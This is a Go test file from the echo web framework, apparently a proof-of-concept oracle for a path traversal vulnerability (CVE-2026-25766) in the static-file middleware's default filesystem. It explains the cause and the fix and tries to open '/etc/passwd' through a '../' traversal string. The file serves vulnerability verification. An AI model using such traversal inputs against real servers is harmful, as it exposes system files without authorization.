package echo

import (
	"fmt"
	"testing"
)

// PoC for CVE-2026-25766 / GHSA (Windows path traversal via backslash in
// middleware.Static default filesystem). The root cause is echo's defaultFS:
// on base, newDefaultFS() leaves fs.fs == nil and defaultFS.Open() falls back
// to os.Open(name), which happily resolves "../" segments relative to the
// process working directory and escapes the intended static root. The fix
// switches defaultFS to os.DirFS(dir), whose Open rejects any path containing
// "..". The backslash angle in the advisory is just the Windows-specific way
// the middleware delivers the "../" sequence to Open; the underlying
// defaultFS.Open escape is reproducible on any OS with forward slashes.
func TestPocOracleDefaultFSTraversal(t *testing.T) {
	dfs := newDefaultFS()

	// Absolute-from-root traversal: on the unpatched base os.Open clamps ".."
	// at "/" and opens a file completely outside the static root.
	target := "../../../../../../../../../etc/passwd"
	f, err := dfs.Open(target)
	if err == nil {
		defer f.Close()
		fmt.Printf("defaultFS.Open(%q) SUCCEEDED -> read a file outside the static root\n", target)
		fmt.Println("POC_EXPLOIT_SUCCEEDED")
		return
	}
	fmt.Printf("defaultFS.Open(%q) rejected: %v\n", target, err)
	fmt.Println("POC_BLOCKED")
}
